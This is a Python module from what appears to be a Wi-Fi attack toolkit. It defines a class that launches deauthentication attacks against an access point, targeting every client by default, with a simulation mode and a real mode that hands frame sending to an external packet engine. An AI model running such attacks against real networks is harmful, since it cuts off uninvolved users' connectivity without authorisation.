# modules/attacks/deauth.py
import time
import logging
from scapy.all import *

logger = logging.getLogger(__name__)

class DeauthAttack:
    """
    Deauthentication Attack Module
    Sends deauth frames to disconnect clients from an AP.
    """
    def __init__(self, interface, packet_engine):
        self.interface = interface
        self.packet_engine = packet_engine
        self.running = False
        
    def run(self, target_bssid, target_client="ff:ff:ff:ff:ff:ff", count=5, interval=0.1):
        """
        Execute the deauth attack
        
        Args:
            target_bssid (str): MAC address of the target AP
            target_client (str): MAC address of the target client (default broadcast)
            count (int): Number of packets to send
            interval (float): Delay between packets
        """
        self.running = True
        logger.info(f"[Attack] Starting Deauth on {target_bssid} -> {target_client} ({count} pkts)")
        
        # Check if we are running in simulation (MockPacketEngine)
        if hasattr(self.packet_engine, "_simulate_traffic"):
            # Simulation Mode
            for i in range(count):
                if not self.running:
                    break
                self.packet_engine.deauth_attack(target_bssid, count=1)
                time.sleep(interval)
        else:
            # Real Mode (Linux/Scapy)
            # frame construction logic would go here, effectively delegating to packet_engine
            # but wrapping it for higher level control
            try:
                self.packet_engine.send_deauth(target_client, target_bssid, count=count)
            except Exception as e:
                logger.error(f"Deauth failed: {e}")
                
        logger.info("[Attack] Deauth completed")
        self.running = False
        
    def stop(self):
        self.running = False
